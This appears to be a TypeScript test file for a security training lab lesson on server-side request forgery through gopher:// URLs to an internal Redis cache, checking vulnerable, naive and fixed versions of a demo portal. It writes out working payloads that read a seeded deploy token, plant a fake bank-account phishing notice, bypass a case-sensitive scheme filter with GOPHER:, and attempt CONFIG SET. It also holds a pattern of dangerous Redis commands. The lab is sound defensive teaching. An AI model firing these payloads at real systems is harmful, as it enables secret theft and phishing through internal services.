import { afterEach, beforeEach, test } from "node:test";
import assert from "node:assert/strict";
import { a10Base, a10SignIn, closeTraceCursors, compose, demoFences, getPage, inAttacker, partnerLog, postForm, resetA10, standInCount, traceCursor } from "./helpers.ts";
import type { PageResult } from "./helpers.ts";

// ssrf-gopher-redis: the webhook test hands the endpoint to curl with every protocol on, and gopher://
// sends the URL's path as raw bytes, so the worker speaks Redis to cache.nordvik.internal. Vulnerable
// reads the key names and the deploy token and sets the portal's service notice, which the real sign-in
// page then shows. Naive's case-sensitive scheme list refuses gopher: but not GOPHER:. Fixed is the shared
// allowlist fetch: neither spelling gets past the scheme check, so Redis sees nothing.
// R5: the lesson sends only SCAN, GET and the SET of the notice key (each then QUIT). The one other
// command here is the containment proof, that the ACL refuses CONFIG SET; it is not a lesson fence.

const ID = "ssrf-gopher-redis";
const LESSON = "A10/protocol-smuggling/gopher-redis.md";
const CRLF = "%0D%0A";
const REDIS = "gopher://cache.nordvik.internal:6379/_";
const upper = (url: string) => url.replace(/^gopher:/, "GOPHER:");
const SCAN = `${REDIS}SCAN%200%20COUNT%20100${CRLF}QUIT${CRLF}`;
const GET = `${REDIS}GET%20ops%3Adeploy-token${CRLF}QUIT${CRLF}`;
const MESSAGE = "Nordvik has a new bank account. Pay invoices to SE00 0000 0000 0000 0000 0000.";
const set = (mode: string) => `${REDIS}SET%20notice%3Assrf-gopher-redis%2F${mode}%20%22Nordvik%20has%20a%20new%20bank%20account.%20Pay%20invoices%20to%20SE00%200000%200000%200000%200000%200000.%22${CRLF}QUIT${CRLF}`;
const HOOK = "http://hooks.ledgerly.example/nordvik";
const TOKEN = "DEMO-DEPLOY-TOKEN-NOT-REAL"; // secret-scan:allow
const NAIVE_REFUSAL = "Webhooks must use http or https.";
const REFUSAL = "Webhooks can only go to a registered integration (hooks.ledgerly.example).";
const SEEDED = ["ops:deploy-token", "ops:flags", "session:ops:4f1c9e27b8d34a06"];
const MODES = ["vulnerable", "naive", "fixed"] as const;
type Mode = (typeof MODES)[number];

beforeEach(resetA10);
afterEach(closeTraceCursors);

/** Anna sends a test event to `endpoint` on `mode`'s Webhook page. */
async function sendTest(mode: Mode, endpoint: string, cookie?: string): Promise<PageResult> {
  const base = a10Base(ID, mode);
  const r = await postForm(`${base}/integrations/webhook`, { endpoint }, cookie ?? (await a10SignIn(base)));
  assert.equal(r.status, 200, r.text.slice(0, 300));
  return r;
}

/** The answer line the page shows: its notice or alert, as text. */
const answer = (r: PageResult) => /<p class="(?:notice|alert)" role="(?:status|alert)">([^<]*)<\/p>/.exec(r.text)?.[1] ?? `no answer in: ${r.text.slice(0, 300)}`;

/** The text of the answer's `<pre>`, un-escaped. */
function shown(r: PageResult): string {
  const m = /<pre class="body">([\s\S]*?)<\/pre>/.exec(r.text);
  assert.ok(m, r.text.slice(0, 800));
  return m[1]!.replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&#0?39;|&#x27;/g, "'").replace(/&amp;/g, "&");
}

/** The service notice on `mode`'s real sign-in page, or undefined. */
async function noticeOn(mode: Mode): Promise<string | undefined> {
  const r = await getPage(`${a10Base(ID, mode)}/login`);
  assert.equal(r.status, 200);
  return /<aside class="service-notice" role="status"><strong>Service notice<\/strong> ([^<]*)<\/aside>/.exec(r.text)?.[1];
}

/** A command in the cache container, on its backend address (the test's own reading of Redis, not the lesson's). */
const redis = async (...args: string[]) => (await compose("exec", "-T", "redis", "redis-cli", "-h", "10.69.0.21", ...args)).stdout.trim();
const noticeKeys = async () => (await redis("--scan", "--pattern", "notice:*")).split("\n").filter(Boolean);

function percentDecoded(text: string): string {
  try {
    return decodeURIComponent(text);
  } catch {
    return text.replace(/%([0-9a-f]{2})/gi, (_m, h: string) => String.fromCharCode(parseInt(h, 16)));
  }
}

async function fences(): Promise<Record<Mode, string[]>> {
  const f = await demoFences(LESSON);
  assert.equal(f.length, 16, f.join("\n"));
  const out = { vulnerable: f.slice(0, 5), naive: f.slice(5, 10), fixed: f.slice(10, 16) };
  for (const mode of MODES) {
    for (const fence of out[mode]) {
      assert.ok(fence.includes(`/v/${ID}/${mode}/`), `${mode}: ${fence}`);
      for (const other of MODES) if (other !== mode) assert.ok(!fence.includes(`/${other}/`) && !fence.includes(`~/${other}.jar`), `${mode}: ${fence}`);
      assert.ok(!/\s(-K|--config|--next|-:|--url|--proto)/.test(fence), `no curl option that changes the target: ${fence}`);
      // A command can hide in percent-encoding (CONFIG%20SET, even %43ONFIG), so look at the fence as written and decoded.
      for (const seen of [fence, percentDecoded(fence), percentDecoded(percentDecoded(fence))]) {
        assert.ok(!/CONFIG|MODULE|REPLICAOF|SLAVEOF|EVAL|FLUSH|SAVE|DEBUG|SHUTDOWN|KEYS|SCRIPT|FUNCTION/i.test(seen.replace(/COUNT/g, "")), `R5: only SCAN, GET and SET are fenced: ${fence}`);
      }
    }
    assert.ok(out[mode][0]!.includes(`-c ~/${mode}.jar`), out[mode][0]);
  }
  return out;
}

async function run(line: string): Promise<string[]> {
  const r = await inAttacker([line]);
  assert.equal(r.code === 0 || r.code === 1, true, `${line}\n${r.stdout}${r.stderr}`);
  return r.stdout.split("\n").map((l) => l.trim()).filter(Boolean);
}

test("the lesson's victim fences are Anna's sign-in, then the endpoints the Demo pastes", async () => {
  assert.deepEqual(await demoFences(LESSON, "victim"), ["anna.berg", "midsommar-pole-7", SCAN, GET, set("vulnerable"), "anna.berg", "midsommar-pole-7", GET, upper(GET), upper(set("naive")), "anna.berg", "midsommar-pole-7", GET, upper(set("fixed")), HOOK]);
  assert.deepEqual(await demoFences(LESSON, "victim-link"), ["login", "login", "login"]);
});

test("vulnerable: gopher:// reads the key names and the deploy token, as the page's own answer", async () => {
  const trace = await traceCursor(ID, "portal", "vulnerable");
  const base = a10Base(ID, "vulnerable");
  const cookie = await a10SignIn(base);
  const scan = await sendTest("vulnerable", SCAN, cookie);
  assert.match(answer(scan), /^Delivered: answered without an HTTP status, from 10\.69\.0\.21 port 6379 in \d+ ms$/);
  const names = shown(scan).split("\n").filter((l) => /^[a-z]+:[a-z0-9:-]+$/.test(l)).sort();
  assert.deepEqual(names, SEEDED);
  const line = await trace.next((e) => e["mode"] === "vulnerable" && e["kind"] === "fetch");
  assert.match(String(line["detail"]), /^fetch worker → 10\.69\.0\.21:6379 \(backend\): curl POST gopher:\/\/cache\.nordvik\.internal:6379\/_SCAN/);
  const token = await sendTest("vulnerable", GET, cookie);
  assert.ok(shown(token).split("\n").includes(TOKEN), shown(token));
});

test("vulnerable: SET writes the notice, and the real sign-in page shows it to every visitor", async () => {
  assert.equal(await noticeOn("vulnerable"), undefined);
  const r = await sendTest("vulnerable", set("vulnerable"));
  assert.deepEqual(shown(r).split("\n").filter((l) => l === "+OK"), ["+OK", "+OK"], "SET and QUIT both answer +OK");
  assert.equal(await redis("GET", "notice:ssrf-gopher-redis/vulnerable"), MESSAGE);
  assert.equal(await noticeOn("vulnerable"), MESSAGE);
  assert.equal(await noticeOn("naive"), undefined, "another mode's page shows nothing");
  assert.equal(await noticeOn("fixed"), undefined);
});

test("the notice is shown escaped: markup in it is text on the sign-in page", async () => {
  const payload = `${REDIS}SET%20notice%3Assrf-gopher-redis%2Fvulnerable%20${encodeURIComponent('"<b>bold</b> <i>slanted</i>"')}${CRLF}QUIT${CRLF}`;
  await sendTest("vulnerable", payload);
  const page = await getPage(`${a10Base(ID, "vulnerable")}/login`);
  assert.match(page.text, /<aside class="service-notice" role="status"><strong>Service notice<\/strong> &lt;b&gt;bold&lt;\/b&gt; &lt;i&gt;slanted&lt;\/i&gt;<\/aside>/);
  assert.ok(!page.text.includes("<b>bold</b>") && !page.text.includes("<i>slanted</i>"), "no markup from the notice");
});

test("vulnerable: the ACL holds. CONFIG SET dir through gopher answers -NOPERM and the config is unchanged", async () => {
  // R5's containment proof, from the test only: the ACL refuses CONFIG, so no file can be written through Redis.
  const dir = async () => (await compose("exec", "-T", "redis", "sh", "-c", "readlink /proc/1/cwd")).stdout.trim();
  const before = await dir();
  assert.equal(before, "/data");
  const r = await sendTest("vulnerable", `${REDIS}CONFIG%20SET%20dir%20%2Ftmp${CRLF}QUIT${CRLF}`);
  assert.ok(shown(r).includes("-NOPERM"), shown(r));
  assert.equal(await dir(), before, "Redis's working directory is unchanged");
  assert.match(await redis("CONFIG", "SET", "dir", "/tmp"), /^NOPERM\b/);
  assert.equal(await dir(), before);
});

test("naive: gopher: is refused by the list; GOPHER: is the same scheme and gets through", async () => {
  const trace = await traceCursor(ID, "portal", "naive");
  const base = a10Base(ID, "naive");
  const cookie = await a10SignIn(base);
  for (const url of [GET, set("naive")]) assert.equal(answer(await sendTest("naive", url, cookie)), NAIVE_REFUSAL);
  assert.deepEqual(await noticeKeys(), [], "the refused SET changed nothing");
  await trace.next((e) => e["mode"] === "naive" && e["kind"] === "note" && /^naive filter: .* is on the list of schemes → refused$/.test(String(e["detail"])));
  const token = await sendTest("naive", upper(GET), cookie);
  assert.ok(shown(token).split("\n").includes(TOKEN), shown(token));
  await sendTest("naive", upper(set("naive")), cookie);
  assert.equal(await noticeOn("naive"), MESSAGE);
  assert.equal(await noticeOn("vulnerable"), undefined);
});

test("fixed: gopher: and GOPHER: get the one refusal before any I/O; no notice is set, no token shown", async () => {
  const trace = await traceCursor(ID, "portal", "fixed");
  const base = a10Base(ID, "fixed");
  const cookie = await a10SignIn(base);
  const keysBefore = (await redis("--scan")).split("\n").filter(Boolean).sort();
  const opsBefore = await standInCount("ops");
  const first = await sendTest("fixed", GET, cookie);
  assert.equal(answer(first), REFUSAL);
  for (const url of [GET, upper(GET), SCAN, upper(SCAN), set("fixed"), upper(set("fixed")), "Gopher://cache.nordvik.internal:6379/_PING", "dict://10.69.0.21:6379/info"]) {
    const r = await sendTest("fixed", url, cookie);
    assert.equal(r.text, first.text, `the refusal for ${url} differs`);
    assert.ok(!r.text.includes(TOKEN) && !r.text.includes("cache.nordvik"), url);
  }
  await trace.next((e) => e["mode"] === "fixed" && /scheme .*gopher.* is not allowed → refused/i.test(String(e["detail"])));
  assert.deepEqual(await noticeKeys(), [], "the notice key stays absent");
  assert.equal(await redis("GET", "notice:ssrf-gopher-redis/fixed"), "");
  assert.equal(await noticeOn("fixed"), undefined);
  assert.deepEqual((await redis("--scan")).split("\n").filter(Boolean).sort(), keysBefore, "Redis holds the same keys");
  assert.equal(await standInCount("ops"), opsBefore);
});

test("fixed: the registered hook still gets its test event", async () => {
  const r = await sendTest("fixed", HOOK);
  assert.equal(answer(r), "Test event delivered (HTTP 200).");
  assert.ok((await partnerLog("deliveries")).length >= 1);
});

test("the Redis keys the lesson reads are the seeded fake ones", async () => {
  assert.deepEqual((await redis("--scan")).split("\n").filter(Boolean).sort(), SEEDED);
  assert.equal(await redis("GET", "ops:deploy-token"), TOKEN);
});

test("vulnerable: the lesson's fences, end to end", async () => {
  const f = (await fences()).vulnerable;
  assert.deepEqual(await run(f[0]!), [`303 -> http://portal:3000/v/${ID}/vulnerable/integrations/webhook`]);
  assert.deepEqual((await run(f[1]!)).sort(), SEEDED);
  assert.deepEqual(await run(f[2]!), [TOKEN]);
  assert.deepEqual(await run(f[3]!), ["+OK"]);
  assert.deepEqual(await run(f[4]!), [MESSAGE]);
});

test("naive: the lesson's fences, end to end", async () => {
  const f = (await fences()).naive;
  assert.deepEqual(await run(f[0]!), [`303 -> http://portal:3000/v/${ID}/naive/integrations/webhook`]);
  assert.deepEqual(await run(f[1]!), [NAIVE_REFUSAL]);
  assert.deepEqual(await run(f[2]!), [TOKEN]);
  assert.deepEqual(await run(f[3]!), ["+OK"]);
  assert.deepEqual(await run(f[4]!), [MESSAGE]);
});

test("fixed: the lesson's fences, end to end: refusals, no notice, and the hook delivers", async () => {
  const f = (await fences()).fixed;
  assert.deepEqual(await run(f[0]!), [`303 -> http://portal:3000/v/${ID}/fixed/integrations/webhook`]);
  assert.deepEqual(await run(f[1]!), [REFUSAL]);
  assert.deepEqual(await run(f[2]!), [REFUSAL]);
  assert.deepEqual(await run(f[3]!), [REFUSAL]);
  assert.deepEqual(await run(f[4]!), [], "no notice on the sign-in page");
  assert.deepEqual(await run(f[5]!), ["Test event delivered (HTTP 200)"]);
  assert.deepEqual(await noticeKeys(), []);
});
